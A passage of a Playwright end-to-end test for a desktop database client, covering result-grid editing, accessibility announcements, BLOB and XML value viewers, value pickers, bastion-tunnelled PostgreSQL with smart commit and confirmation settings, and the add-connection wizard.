    }
    assert.deepEqual(copiedRows.trimEnd().split("\n"), ["1\tbulk one\t1", "2\tTWO\t1", "4\tpasted three\t1", "5\tpasted four\t1"]);
    // Nothing pending is left to undo after saving.
    assert.ok(await panel.getByRole("button", { name: "Undo", exact: true }).isDisabled());
  }
  // Wait for the table tab to finish closing before opening the next query: closing is
  // asynchronous and its completion can otherwise overtake the following double click.
  const editedTableTab = page.locator(".tabbar .tab.active");
  const editedTableHandle = await editedTableTab.elementHandle();
  await page.keyboard.press("Control+w");
  await page.waitForFunction((tab) => !tab.isConnected, editedTableHandle);

  // Needs (e2e/steps.mjs): smoke_edit with the rows editing table data left (its fourth among them), in the explorer's MySQL session.
  step("editing a simple query result, while joins stay read-only", { needs: ["editing table data: cells, NULL, delete and insert applied in one transaction"] });
  // The real double-click gesture was checked above. Trigger it directly here: the first
  // click can collapse a long tree and move the row before the second mouse event arrives.
  await mysqlSchema.dispatchEvent("dblclick");
  panel = page.locator(".tab-panel:not([hidden])");
  await panel.locator(".status-connected").waitFor();
  const queryDatabase = panel.getByLabel("Database", { exact: true });
  await page.waitForFunction((el) => !el.disabled && el.value === "spelaion", await queryDatabase.elementHandle());
  await panel.locator(".cm-content").click();
  await page.keyboard.insertText("select id, name from smoke_edit order by id;");
  // Hold just the metadata response to check how the grid behaves on a slow link.
  await page.evaluate(() => {
    const fetch = window.fetch;
    const ipc = (command) => window.__TAURI_INTERNALS__.convertFileSrc(command, "ipc");
    const commands = new Map(["query_page_supported", "run_query_page", "query_key_table", "editable_query_table"].map((name) => [ipc(name), name]));
    const calls = [];
    let release;
    const held = new Promise((resolve) => { release = resolve; });
    window.__resultMetadata = { calls, release, restore: () => { window.fetch = fetch; } };
    window.fetch = async (input, options) => {
      const command = commands.get(input);
      if (command) calls.push(command);
      const response = await fetch(input, options);
      if (command === "query_key_table") await held;
      return response;
    };
  });
  try {
    await run(panel);
    const rowActions = panel.getByRole("toolbar", { name: "Row actions" });
    await panel.locator(".grid-scroller").waitFor();
    await rowActions.getByText("Checking editability…", { exact: true }).waitFor();
    const add = rowActions.getByRole("button", { name: "Add row" });
    assert.ok(await add.isDisabled(), "row actions appear before editability is known");
    await page.evaluate(() => window.__resultMetadata.release());
    await add.and(panel.locator(":enabled")).waitFor();
    assert.deepEqual(await page.evaluate(() => window.__resultMetadata.calls), ["run_query_page", "query_key_table"]);
  } finally {
    await page.evaluate(() => {
      window.__resultMetadata.release();
      window.__resultMetadata.restore();
      delete window.__resultMetadata;
    });
  }
  // What a screen reader is given as the selection moves (SDB-425): the canvas grid's active
  // descendant is a cell of its own for each move, its row, visible column and value written
  // before it becomes the active descendant, once per move, and again after an edit.
  const announceGrid = panel.locator(".grid-scroller");
  const announced = (pattern, column = null) => page.waitForFunction(([source, column]) => {
    const grid = document.querySelector(".tab-panel:not([hidden]) .grid-scroller");
    const id = grid?.getAttribute("aria-activedescendant");
    const cell = id ? document.getElementById(id) : null;
    return Boolean(cell && new RegExp(source).test(cell.textContent ?? "")
      && (column === null || cell.getAttribute("aria-colindex") === column));
  }, [pattern.source, column]);
  const announcements = () => page.evaluate(() => window.__announcements.length);
  await announceGrid.evaluate((grid) => {
    window.__announcements = [];
    window.__announcer?.disconnect();
    window.__announcer = new MutationObserver(() => window.__announcements.push(grid.getAttribute("aria-activedescendant")));
    window.__announcer.observe(grid, { attributes: true, attributeFilter: ["aria-activedescendant"] });
  });
  const announceMove = async (key, pattern) => {
    const before = await announcements();
    await page.keyboard.press(key);
    await announced(pattern);
    // Nothing more arrives for the same move: no duplicate, no late stale answer.
    await page.waitForTimeout(400);
    assert.equal(await announcements() - before, 1, `one announcement for ${key}`);
  };
  {
    const box = await announceGrid.boundingBox();
    await page.mouse.click(box.x + 52 + 20, box.y + 34 + 12);
    await announced(/^Row 1, id \(/);
    await announceMove("ArrowRight", /^Row 1, name \(/);
    await announceMove("ArrowDown", /^Row 2, name \(/);
    await announceMove("ArrowUp", /^Row 1, name \(/);
    // The accessibility tree (what AT-SPI and UI Automation read) names the active cell with
    // that text, and the focused grid points at it.
    // Read together, once the active cell is there: a re-render between two reads could leave
    // an id with no cell (SDB-449).
    const { activeId, cellText } = await (await page.waitForFunction(() => {
      const grid = document.querySelector(".tab-panel:not([hidden]) .grid-scroller");
      const id = grid?.getAttribute("aria-activedescendant");
      const text = id ? document.getElementById(id)?.textContent : null;
      return text && /^Row 1, name \(/.test(text) ? { activeId: id, cellText: text } : null;
    })).jsonValue();
    const cdp = await page.context().newCDPSession(page);
    const { root: domRoot } = await cdp.send("DOM.getDocument", { depth: 0 });
    const selector = await page.evaluate((id) => `#${CSS.escape(id)}`, activeId);
    const { nodeId: cellNode } = await cdp.send("DOM.querySelector", { nodeId: domRoot.nodeId, selector });
    const { nodes: cellAx } = await cdp.send("Accessibility.getPartialAXTree", { nodeId: cellNode, fetchRelatives: false });
    assert.equal(cellAx[0].name?.value, cellText);
    const { nodeId: gridNode } = await cdp.send("DOM.querySelector", { nodeId: domRoot.nodeId, selector: ".tab-panel:not([hidden]) .grid-scroller" });
    const { nodes: gridAx } = await cdp.send("Accessibility.getPartialAXTree", { nodeId: gridNode, fetchRelatives: false });
    const descendant = (gridAx[0].properties ?? []).find((property) => property.name === "activedescendant");
    assert.equal(descendant?.value?.relatedNodes?.[0]?.backendDOMNodeId, cellAx[0].backendDOMNodeId, "the grid's active descendant is that cell");
    // A hidden column is skipped: the cell says its visible column and position.
    await page.mouse.click(box.x + 52 + 20, box.y + 18, { button: "right" });
    await panel.locator(".result-grid-menu").getByRole("menuitem", { name: "Hide id" }).click();
    await page.mouse.click(box.x + 52 + 20, box.y + 34 + 12);
    await announced(/^Row 1, name \(/, "1");
    await announceMove("ArrowDown", /^Row 2, name \(/);
    await panel.locator(".grid-footer .grid-hidden").click();
    await panel.getByRole("dialog", { name: "Columns" }).getByRole("button", { name: "Show all" }).click();
    await page.keyboard.press("Escape");
    await page.waitForFunction(() => document.querySelector(".tab-panel:not([hidden]) .grid-hidden") === null);
  }
  {
    const box = await panel.locator(".grid-scroller").boundingBox();
    await page.mouse.dblclick(box.x + 52 + 110 + 20, box.y + 34 + 12);
    const editor = panel.locator("input.cell-editor").and(panel.getByRole("textbox", { name: "New value for name" }));
    await editor.fill("query edit");
    await editor.press("Enter");
    // Back in the grid, the edited value is said (SDB-425).
    await announced(/^Row 1, name \(.*\): query edit$/);
    await page.keyboard.press("Enter");
    const valueEditor = panel.locator(".cell-viewer").getByRole("textbox", { name: "New value for name" });
    await valueEditor.fill("viewer shortcut");
    const valueBar = panel.locator(".cell-viewer").getByRole("toolbar", { name: "Value actions" });
    assert.ok((await valueBar.boundingBox()).y >= (await valueEditor.boundingBox()).y + (await valueEditor.boundingBox()).height, "the value actions are below the editor");
    const beforeSave = await panel.getByRole("button", { name: /^Result 1(?!\d)/ }).elementHandle();
    await valueEditor.press("Control+s");
    await panel.getByRole("status").filter({ hasText: "Applied 1 change" }).waitFor();
    await page.waitForFunction((el) => !el.isConnected, beforeSave);
    await panel.getByRole("button", { name: "Add row" }).and(panel.locator(":enabled")).waitFor();
    const updated = await panel.locator(".grid-scroller").boundingBox();
    await page.mouse.click(updated.x + 52 + 110 + 20, updated.y + 34 + 12);
    await page.keyboard.press("Enter");
    await panel.locator(".cell-viewer").getByRole("textbox", { name: "New value for name" }).waitFor();
    // The viewer shows the cell of the result read again after the save (SDB-449).
    await page.waitForFunction(() => document.querySelector(".tab-panel:not([hidden]) .cell-viewer textarea")?.value === "viewer shortcut");
  }
  // Columns named through the table's alias, with a filter, are as editable as bare names
  // (SDB-630, ADR-107): the row edit bar offers Add row and no read-only line is drawn.
  for (const aliased of [
    "select s.id, s.name from smoke_edit s where s.id > 0 order by s.id;",
    "select s.* from smoke_edit s where s.id > 0 order by s.id;",
  ]) {
    await panel.locator(".cm-content").click();
    await page.keyboard.press("Control+a");
    await page.keyboard.insertText(aliased);
    const before = await panel.getByRole("button", { name: /^Result 1(?!\d)/ }).elementHandle();
    await run(panel);
    await page.waitForFunction((el) => !el.isConnected, before);
    await panel.getByRole("toolbar", { name: "Row actions" }).getByRole("button", { name: "Add row" }).and(panel.locator(":enabled")).waitFor();
    assert.equal(await panel.locator(".grid-footer").getByText(/^Read-only:/).count(), 0, `${aliased} is editable`);
  }
  await panel.locator(".cm-content").click();
  await page.keyboard.press("Control+a");
  await page.keyboard.insertText("select * from smoke_edit a join smoke_edit b on a.id = b.id;");
  const previousEditResult = await panel.getByRole("button", { name: /^Result 1(?!\d)/ }).elementHandle();
  await run(panel);
  await page.waitForFunction((el) => !el.isConnected, previousEditResult);
  await panel.locator(ROWS, { hasText: "4 rows" }).waitFor();
  // A read-only query result draws no row edit bar; its line says why, in the core's words
  // (ADR-099, point 8).
  await panel.locator(".grid-footer").getByText("Read-only: a query result that is not a plain SELECT of one table", { exact: true }).waitFor();
  assert.ok(await panel.locator(".grid-footer").evaluate((footer) => Math.abs(footer.getBoundingClientRect().top - footer.previousElementSibling.getBoundingClientRect().bottom) < 1 && !footer.nextElementSibling), "nothing sits between the grid and the read-only line, or under it (SDB-601)");
  assert.equal(await panel.locator(".result-row-actions").count(), 0, "a read-only query result has no row edit bar");
  assert.equal(await panel.getByRole("button", { name: "Add row" }).count(), 0);
  assert.equal(await panel.getByRole("button", { name: "Save changes" }).count(), 0);
  await shot("sdb-580-query-read-only-light");
  {
    await darkShot("sdb-580-query-read-only-dark");
  }
  // A join is not paged (ADR-054: its pages could not be fetched exactly): it ran as written,
  // every row at once, with no page controls.
  assert.equal(await panel.getByRole("group", { name: "Query result pages" }).count(), 0);

  // Needs (e2e/steps.mjs): on the MySQL query tab the step before opened.
  step("value viewers: an image BLOB previewed, saved to a file and loaded from one; XML pretty-printed", { needs: ["editing a simple query result, while joins stay read-only"] });
  {
    // Real PNG files (the app's icons): the core recognises them by their bytes.
    const iconPath = join(root, "apps/desktop/src-tauri/icons/128x128@2x.png");
    const icon = readFileSync(iconPath);
    const smallIcon = join(root, "apps/desktop/src-tauri/icons/32x32.png");
    await replaceQuery(panel, [
      // No DROP: the guard would ask first. The table stays in the test database.
      "create table if not exists smoke_blob (id int primary key, img longblob, doc text);",
      "delete from smoke_blob where id = 1;",
      `insert into smoke_blob values (1, X'${icon.toString("hex")}', '<order id="7"><line>pen</line><line>ink</line></order>');`,
    ].join("\n"));
    await run(panel);
    await panel.locator(".statusline", { hasText: "3 OK, 0 failed, 0 not run" }).waitFor();
    // A single plain SELECT of one table with its key: an editable result.
    await replaceQuery(panel, "select id, img from smoke_blob order by id;");
    await run(panel);
    await panel.locator(ROWS, { hasText: "1 row" }).waitFor();
    await panel.getByRole("button", { name: "Add row" }).and(panel.locator(":enabled")).waitFor();
    const openImage = async () => {
      const box = await panel.locator(".grid-scroller").boundingBox();
      await page.mouse.click(box.x + 52 + 20, box.y + 34 + 12);
      await page.keyboard.press("ArrowRight");
      await page.keyboard.press("Enter");
    };
    await openImage();
    const viewer = panel.locator(".cell-viewer");
    const image = viewer.getByRole("img", { name: "PNG image in img" });
    await image.waitFor();
    await viewer.getByText("PNG image · 256 × 256 px").waitFor();
    assert.match(await image.getAttribute("src"), /^data:image\/png;base64,iVBORw0KGgo/);
    await viewer.getByText(`${icon.length.toLocaleString("en")} bytes`).waitFor();
    await shot("05h-value-image");
    // The same bytes as a hex dump.
    await viewer.getByRole("button", { name: "Hex", exact: true }).click();
    await viewer.locator(".cell-viewer-hex", { hasText: "89 50 4e 47 0d 0a 1a 0a" }).waitFor();
    await viewer.getByRole("button", { name: "Image", exact: true }).click();
    await image.waitFor();
    // Saved byte for byte.
    const savedIcon = join(userDir, "saved-icon.png");
    await page.evaluate((target) => (window.__spelaionSavePath = target), savedIcon);
    await viewer.getByRole("button", { name: "Save to file…" }).click();
    await viewer.getByText(/^Saved .* to .*saved-icon\.png$/).waitFor();
    await page.evaluate(() => delete window.__spelaionSavePath);
    assert.ok(readFileSync(savedIcon).equals(icon), "the saved file has the value's bytes");
    // A file loaded into the cell: one UPDATE by key, applied at once, then the query runs again.
    const beforeLoad = await panel.getByRole("button", { name: /^Result 1(?!\d)/ }).elementHandle();
    await page.evaluate((target) => (window.__spelaionOpenPath = target), smallIcon);
    await viewer.getByRole("button", { name: "Load from file…" }).click();
    await panel.getByRole("status").filter({ hasText: "Loaded 32x32.png into img" }).waitFor();
    await page.evaluate(() => delete window.__spelaionOpenPath);
    await page.waitForFunction((el) => !el.isConnected, beforeLoad);
    await panel.getByRole("button", { name: "Add row" }).and(panel.locator(":enabled")).waitFor();
    await openImage();
    await panel.locator(".cell-viewer").getByText("PNG image · 32 × 32 px").waitFor();
    // The cell menu saves it too, named with the extension the core gives.
    const menuSaved = join(userDir, "menu-icon.png");
    await page.evaluate((target) => (window.__spelaionSavePath = target), menuSaved);
    {
      const box = await panel.locator(".grid-scroller").boundingBox();
      await page.mouse.click(box.x + 52 + 110 + 20, box.y + 34 + 12, { button: "right" });
    }
    await panel.getByRole("menuitem", { name: "Save to file…" }).click();
    await panel.locator(".grid-notice", { hasText: "menu-icon.png" }).waitFor();
    await page.evaluate(() => delete window.__spelaionSavePath);
    assert.ok(readFileSync(menuSaved).equals(readFileSync(smallIcon)), "the cell menu saves the loaded file's bytes");
    // XML in a read-only result is pretty-printed; a value past the limit waits for "Load anyway".
    await replaceQuery(panel, "select concat(doc) as doc, repeat('a', 2200000) as big from smoke_blob;");
    const beforeXml = await panel.getByRole("button", { name: /^Result 1(?!\d)/ }).elementHandle();
    await run(panel);
    await page.waitForFunction((el) => !el.isConnected, beforeXml);
    await panel.locator(ROWS, { hasText: "1 row" }).waitFor();
    {
      const box = await panel.locator(".grid-scroller").boundingBox();
      await page.mouse.click(box.x + 52 + 20, box.y + 34 + 12);
      await page.keyboard.press("Enter");
    }
    const xmlViewer = panel.locator(".cell-viewer");
    await xmlViewer.locator(".cell-viewer-xml").waitFor();
    assert.equal(await xmlViewer.locator(".cell-viewer-value").innerText(), '<order id="7">\n  <line>pen</line>\n  <line>ink</line>\n</order>');
    await shot("05i-value-xml");
    await page.keyboard.press("ArrowRight");
    await xmlViewer.getByText("This value is 2.1 MB, more than the 2 MB shown at once.").waitFor();
    await xmlViewer.getByRole("button", { name: "Load anyway" }).click();
    await xmlViewer.getByText("2,200,000 characters").waitFor();
  }
  // Needs (e2e/steps.mjs): on the MySQL query tab the simple-result step opened.
  step("value pickers: a date and time, allowed values, and a row of the referenced table found by pages", { needs: ["editing a simple query result, while joins stay read-only"] });
  {
    await replaceQuery(panel, [
      // No DROP: the guard would ask first. The tables stay in the test database.
      "create table if not exists smoke_pick_ref (id int primary key, name varchar(40));",
      "create table if not exists smoke_pick (id int primary key, due datetime(3), mood enum('sad','ok','happy'), status varchar(10) check (status in ('new','paid')), ref_id int, foreign key (ref_id) references smoke_pick_ref (id));",
      "delete from smoke_pick where id > 0;",
      "delete from smoke_pick_ref where id > 0;",
      "insert into smoke_pick_ref (id, name) with recursive s (n) as (select 1 union all select n + 1 from s where n < 120) select n, concat('customer ', n) from s;",
      "insert into smoke_pick values (1, '2026-01-31 10:20:30.120', 'sad', 'new', 5);",
    ].join("\n"));
    await run(panel);
    await panel.locator(".statusline", { hasText: "6 OK, 0 failed, 0 not run" }).waitFor();
    // The setup script left no result: the status line tells when the query has run.
    await replaceQuery(panel, "select id, due, mood, status, ref_id from smoke_pick order by id;");
    await run(panel);
    await panel.locator(ROWS, { hasText: "1 row" }).waitFor();
    await panel.getByRole("button", { name: "Add row" }).and(panel.locator(":enabled")).waitFor();
    {
      const box = await panel.locator(".grid-scroller").boundingBox();
      await page.mouse.click(box.x + 52 + 20, box.y + 34 + 12);
      await page.keyboard.press("ArrowRight");
      await page.keyboard.press("Enter");
    }
    const viewer = panel.locator(".cell-viewer");
    const valueText = viewer.getByRole("textbox", { name: "New value for due" });
    // A date and time: the column keeps 3 digits, written as the grid shows it, which for MySQL
    // is the server's own text, every digit of the column's precision (SDB-122).
    const datePicker = viewer.getByRole("region", { name: "Pick a date and time" });
    await datePicker.waitFor();
    assert.equal(await datePicker.getByLabel("Date").inputValue(), "2026-01-31");
    assert.equal(await datePicker.getByLabel("Time").inputValue(), "10:20:30");
    assert.equal(await datePicker.getByLabel("Fraction of a second").inputValue(), "120");
    await datePicker.getByText("This column keeps 3 digits of a second.").waitFor();
    await datePicker.getByLabel("Date").fill("2026-11-10");
    await datePicker.getByLabel("Time").fill("09:05:07");
    await datePicker.getByLabel("Fraction of a second").fill("5");
    await page.waitForFunction((el) => el.value === "2026-11-10 09:05:07.500", await valueText.elementHandle());
    // More digits than the column keeps are refused by the core, and what was typed stays.
    await datePicker.getByLabel("Fraction of a second").evaluate((el) => el.removeAttribute("maxlength"));
    await datePicker.getByLabel("Fraction of a second").fill("1234");
    await datePicker.getByRole("alert").filter({ hasText: "up to 3 digits" }).waitFor();
    assert.equal(await valueText.inputValue(), "2026-11-10 09:05:07.500");
    await datePicker.getByLabel("Fraction of a second").fill("5");
    await shot("05j-picker-date");
    // An enum: its values from the catalog.
    await viewer.getByRole("button", { name: "Row", exact: true }).click();
    await viewer.getByRole("button", { name: "Show the value of mood" }).click();
    const moodPicker = viewer.getByRole("region", { name: "Pick a value" });
    await moodPicker.getByText("The values of the column's enum type.").waitFor();
    assert.deepEqual(await moodPicker.locator(".value-picker-value").allInnerTexts(), ["sad", "ok", "happy"]);
    assert.ok(await moodPicker.getByRole("radio", { name: "sad" }).isChecked());
    await moodPicker.getByRole("radio", { name: "happy" }).check();
    await page.waitForFunction((el) => el.value === "happy", await viewer.getByRole("textbox", { name: "New value for mood" }).elementHandle());
    await shot("05k-picker-enum");
    // A CHECK list.
    await viewer.getByRole("button", { name: "Row", exact: true }).click();
    await viewer.getByRole("button", { name: "Show the value of status" }).click();
    await viewer.getByText("The values its CHECK constraint allows.").waitFor();
    await viewer.getByRole("radio", { name: "paid" }).check();
    await page.waitForFunction((el) => el.value === "paid", await viewer.getByRole("textbox", { name: "New value for status" }).elementHandle());
    // A foreign key: the referenced table a page at a time, searched by the core.
    await viewer.getByRole("button", { name: "Row", exact: true }).click();
    await viewer.getByRole("button", { name: "Show the value of ref_id" }).click();
    const keyPicker = viewer.getByRole("region", { name: "Pick a row of smoke_pick_ref" });
    const keyRows = keyPicker.getByRole("list", { name: "Rows of smoke_pick_ref" });
    await keyPicker.getByText("Rows 1–50").waitFor();
    assert.equal(await keyRows.getByRole("button").count(), 50);
    assert.match(await keyRows.getByRole("button", { pressed: true }).innerText(), /^5\s*customer 5$/);
    await keyPicker.getByRole("button", { name: "Next", exact: true }).click();
    await keyPicker.getByText("Rows 51–100").waitFor();
    await keyPicker.getByRole("button", { name: "Next", exact: true }).click();
    await keyPicker.getByText("Rows 101–120").waitFor();
    assert.ok(await keyPicker.getByRole("button", { name: "Next", exact: true }).isDisabled());
    await keyPicker.getByRole("searchbox", { name: "Search smoke_pick_ref" }).fill("customer 77");
    await keyPicker.locator(".value-picker-row:not(.value-picker-row-head)", { hasText: "customer 77" }).waitFor();
    await page.waitForFunction((list) => list.querySelectorAll("button.value-picker-row").length === 1, await keyRows.elementHandle());
    await shot("05l-picker-key");
    await keyRows.getByRole("button", { name: /customer 77/ }).click();
    await page.waitForFunction((el) => el.value === "77", await viewer.getByRole("textbox", { name: "New value for ref_id" }).elementHandle());
    // Saved like any edit: one UPDATE by primary key, then the query runs again.
    const beforeSave = await panel.getByRole("button", { name: /^Result 1(?!\d)/ }).elementHandle();
    await viewer.getByRole("textbox", { name: "New value for ref_id" }).press("Control+s");
    await panel.getByRole("status").filter({ hasText: "Applied 1 change" }).waitFor();
    await page.waitForFunction((el) => !el.isConnected, beforeSave);
    await panel.getByRole("button", { name: "Add row" }).and(panel.locator(":enabled")).waitFor();
    {
      const box = await panel.locator(".grid-scroller").boundingBox();
      await page.mouse.click(box.x + 52 + 20, box.y + 34 + 12);
      await page.keyboard.press("Enter");
    }
    await panel.locator(".cell-viewer").getByRole("button", { name: "Row", exact: true }).click();
    await panel.locator(".cell-viewer .row-field").nth(4).waitFor();
    assert.deepEqual(
      await panel.locator(".cell-viewer .row-field dd").allInnerTexts(),
      ["1", "2026-11-10 09:05:07.500", "happy", "paid", "77"],
    );
    await panel.locator(".cell-viewer").getByRole("button", { name: "Cell", exact: true }).click();
  }
  await page.keyboard.press("Control+w");
  if (process.env.SPELAION_E2E_EDIT_ONLY === "1") throw editSmokeComplete;

  step("PostgreSQL behind two bastions with TLS verify-full");
  panel = await newQuery(
    "Postgres behind bastions",
    "select inet_server_addr()::text as server, ssl, version, cipher\nfrom pg_stat_ssl\nwhere pid = pg_backend_pid();",
  );
  await run(panel);
  // First the password (the keychain does not have it yet, so it offers to remember it); then,
  // when the tunnel opens, the fingerprint of each bastion.
  await page.getByRole("dialog").getByText("Password for Postgres behind bastions").waitFor();
  // Offered, and left unticked: the smoke test never writes the user's real keychain.
  await page.getByRole("checkbox", { name: "Remember in the system keychain" }).uncheck();
  await page.getByLabel("Password", { exact: true }).fill("spelaion");
  await page.getByRole("button", { name: "Connect", exact: true }).click();
  for (let hop = 1; hop <= 2; hop++) {
    await page.getByRole("dialog").getByText(`(hop ${hop})`).waitFor();
    if (hop === 1) await shot("08-ssh-fingerprint");
    await page.getByRole("button", { name: "Trust and remember" }).click();
  }
  await panel.locator(ROWS, { hasText: "1 row" }).waitFor();
  await panel.locator(".toolbar .type-badge.badge-prod", { hasText: "PRODUCTION" }).waitFor();
  await shot("09-bastions");
  // Production has smart commit (ADR-031): reads stay in auto-commit, the first change opens a
  // transaction that waits for Commit or Rollback, then the tab is back in auto-commit.
  const prodAutoCommit = panel.locator(".transaction-controls").getByRole("checkbox", { name: /Auto-commit/ });
  await panel.locator(".transaction-controls .smart", { hasText: "smart" }).waitFor();
  assert.ok(await prodAutoCommit.isChecked());
  await replaceQuery(panel, "create temp table smart_tx (id int);");
  await run(panel);
  const prodRisk = page.getByRole("dialog", { name: "Run these statements?" });
  // ADR-098: only data changes on a type no team defines, so the dialog offers to stop asking,
  // for this user only, and says where to turn it back on.
  await prodRisk.getByText(/turns off data change questions on Production for you only/).waitFor();
  await shot("09a-dont-ask-again");
  await prodRisk.getByRole("button", { name: "Run, and don't ask again on Production" }).click();
  await prodRisk.waitFor({ state: "detached" });
  assert.match(readFileSync(join(userDir, "connection-types.toml"), "utf8"), /\[types\.prod\][^[]*waive_confirm_data_changes = true/);
  await panel.locator(".tx-badge", { hasText: "TX open · 1" }).waitFor();
  assert.ok(!(await prodAutoCommit.isChecked()));
  await shot("09a-smart-commit");
  await panel.getByRole("button", { name: "Rollback", exact: true }).click();
  await panel.locator(".tx-badge").waitFor({ state: "detached" });
  await page.waitForFunction(() => document.querySelector(".tab-panel:not([hidden]) .transaction-controls input[type=checkbox]")?.checked === true);
  // The next change runs without the question, in the same tab; smart commit still holds it.
  await replaceQuery(panel, "create temp table smart_tx_again (id int);");
  await run(panel);
  await panel.locator(".tx-badge", { hasText: "TX open · 1" }).waitFor();
  assert.equal(await page.getByRole("dialog", { name: "Run these statements?" }).count(), 0);
  // A drop still asks: no waiver reaches the destructive questions.
  await replaceQuery(panel, "drop table smart_tx_again;");
  await run(panel);
  const prodDrop = page.getByRole("dialog", { name: "Run these statements?" });
  await prodDrop.getByText("DROP: removes the object and everything in it").waitFor();
  assert.equal(await prodDrop.getByRole("button", { name: /don't ask again/ }).count(), 0);
  await prodDrop.getByRole("button", { name: "Cancel" }).click();
  await prodDrop.waitFor({ state: "detached" });
  await panel.getByRole("button", { name: "Rollback", exact: true }).click();
  await panel.locator(".tx-badge").waitFor({ state: "detached" });
  // Turned back on in Settings › Connection types, where the list says it is off for this user.
  await withSettings("types", async (settings) => {
    const production = settings.getByRole("listitem", { name: "Production" });
    await production.getByText(/not asking you before data changes/).waitFor();
    await production.getByRole("button", { name: "Edit…" }).click();
    const prodEditor = page.getByRole("dialog", { name: "Connection type Production" });
    const dontAsk = prodEditor.getByRole("checkbox", { name: "Don't ask me before data changes" });
    assert.ok(await dontAsk.isChecked());
    await dontAsk.uncheck();
    await prodEditor.getByRole("button", { name: "Save" }).click();
    await prodEditor.waitFor({ state: "detached" });
    await production.getByText(/not asking you before data changes/).waitFor({ state: "detached" });
  });
  assert.doesNotMatch(readFileSync(join(userDir, "connection-types.toml"), "utf8"), /waive_confirm_data_changes/);
  // Asked again, in the tab that is still open.
  await replaceQuery(panel, "create temp table smart_tx_asked (id int);");
  await run(panel);
  const askedAgain = page.getByRole("dialog", { name: "Run these statements?" });
  await askedAgain.getByRole("button", { name: "Cancel" }).click();
  await askedAgain.waitFor({ state: "detached" });
  // ADR-101: smart commit turned off for this user, next to the questions in Settings ›
  // Connection types. The list says so and Production's description stops saying that writes
  // wait; a tab connected after it commits each write as it runs, and still asks first.
  await withSettings("types", async (settings) => {
    const production = settings.getByRole("listitem", { name: "Production" });
    await production.getByText("writes wait for Commit", { exact: false }).waitFor();
    await production.getByRole("button", { name: "Edit…" }).click();
    const prodEditor = page.getByRole("dialog", { name: "Connection type Production" });
    const dontHold = prodEditor.getByRole("checkbox", { name: "Don't make my writes wait for Commit" });
    assert.ok(!(await dontHold.isChecked()));
    await dontHold.check();
    await shot("sdb-593-waive-smart-commit");
    await prodEditor.getByRole("button", { name: "Save" }).click();
    await prodEditor.waitFor({ state: "detached" });
    await production.getByText(/your writes not waiting for Commit/).waitFor();
    assert.equal(await production.getByText("writes wait for Commit", { exact: false }).count(), 0);
  });
  assert.match(readFileSync(join(userDir, "connection-types.toml"), "utf8"), /\[types\.prod\][^[]*waive_smart_commit = true/);
  // A new tab: the tab already open keeps the smart commit it connected with.
  const waivedTab = await newQuery("Postgres behind bastions", "create temp table smart_tx_waived (id int);\nselect 1 as done;");
  await run(waivedTab);
  await page.getByRole("dialog").getByText("Password for Postgres behind bastions").waitFor();
  await page.getByRole("checkbox", { name: "Remember in the system keychain" }).uncheck();
  await page.getByLabel("Password", { exact: true }).fill("spelaion");
  await page.getByRole("button", { name: "Connect", exact: true }).click();
  const waivedRisk = page.getByRole("dialog", { name: "Run these statements?" });
  await waivedRisk.getByRole("button", { name: "Run anyway", exact: true }).click();
  await waivedRisk.waitFor({ state: "detached" });
  // The script's last statement returns the one row; the spinner going away is the core ending
  // the run.
  await waivedTab.locator(ROWS, { hasText: "1 row" }).waitFor();
  await page.locator(".tabbar .tab.active .tab-running").waitFor({ state: "detached" });
  // The core reports the tab's transaction: auto-commit, no smart commit, nothing open.
  assert.equal(await waivedTab.locator(".tx-badge").count(), 0, "no transaction left open");
  assert.equal(await waivedTab.locator(".transaction-controls .smart").count(), 0);
  assert.ok(await waivedTab.locator(".transaction-controls").getByRole("checkbox", { name: /Auto-commit/ }).isChecked());
  // Back on, so the steps after this one find Production as it ships.
  await withSettings("types", async (settings) => {
    const production = settings.getByRole("listitem", { name: "Production" });
    await production.getByRole("button", { name: "Edit…" }).click();
    const prodEditor = page.getByRole("dialog", { name: "Connection type Production" });
    await prodEditor.getByRole("checkbox", { name: "Don't make my writes wait for Commit" }).uncheck();
    await prodEditor.getByRole("button", { name: "Save" }).click();
    await prodEditor.waitFor({ state: "detached" });
    await production.getByText(/your writes not waiting for Commit/).waitFor({ state: "detached" });
  });
  assert.doesNotMatch(readFileSync(join(userDir, "connection-types.toml"), "utf8"), /waive_smart_commit/);
  await page.locator(".tabbar .tab.active .close").click();

  step("add connection: catalog by category, test and save (personal, nothing in the repo)");
  await page.getByRole("button", { name: "Add connection", exact: true }).first().click();
  let wizard = page.getByRole("dialog", { name: "Add connection" });
  await wizard.getByRole("heading", { name: "Relational" }).waitFor();
  await wizard.getByRole("heading", { name: "NoSQL" }).waitFor();
  assert.ok(!(await wizard.locator(".engine-card", { hasText: "MySQL" }).isDisabled()));
  assert.ok(!(await wizard.locator(".engine-card", { hasText: "MariaDB" }).isDisabled()));
  // The card named exactly so: "SQL Server LocalDB" is a card of its own on Windows (ADR-068).
  assert.ok(!(await wizard.locator(".engine-card").filter({ has: page.locator(".engine-card-name", { hasText: /^SQL Server$/ }) }).isDisabled()));
  assert.ok(!(await wizard.locator(".engine-card", { hasText: "DuckDB" }).isDisabled()));
  // Oracle is a plugin now (ADR-059); Snowflake is still planned.
  assert.ok(!(await wizard.locator(".engine-card", { hasText: "Oracle" }).isDisabled()));
  assert.ok(await wizard.locator(".engine-card", { hasText: "Snowflake" }).isDisabled());
  await wizard.locator(".engine-card", { hasText: "Snowflake" }).getByText("Coming soon").waitFor();
  // HTTP search engines have a verified official plugin pin.
  for (const name of ["Elasticsearch", "OpenSearch", "Solr", "Meilisearch"]) {
    const card = wizard.locator(".engine-card", { hasText: name });
    assert.ok(!(await card.isDisabled()), `${name} has a verified official plugin pin`);
  }
  assert.equal(await wizard.locator(".engine-card", { hasText: "Open Distro" }).count(), 0);
  // Every card shows a mark that loaded, or the icon set's database or folder (SDB-363): never
  // a text character, and the engines with a licensed mark show theirs.
  const marks = await wizard.locator(".engine-card").evaluateAll((cards) => Promise.all(cards.map(async (card) => {
    // A mark's mask or its multicolored file (ADR-099, ADR-103), as `markDrawn`.
    const mark = card.querySelector(".engine-mark");
    let loaded = false;
    if (mark) {
      const url = /^url\("(.+)"\)$/.exec(mark.style.getPropertyValue("--mark").trim())?.[1];
      const image = new Image();
      if (url) image.src = url;
      const style = getComputedStyle(mark);
      loaded = Boolean(url) && await image.decode().then(() => image.naturalWidth > 0, () => false) &&
        (style.backgroundImage !== "none" || style.backgroundColor !== "rgba(0, 0, 0, 0)");
    }
    return { name: card.textContent.trim(), img: Boolean(mark), loaded, icon: Boolean(card.querySelector(".engine-icon-fallback svg")) };
  })));
  assert.ok(marks.length > 40, `${marks.length} cards`);
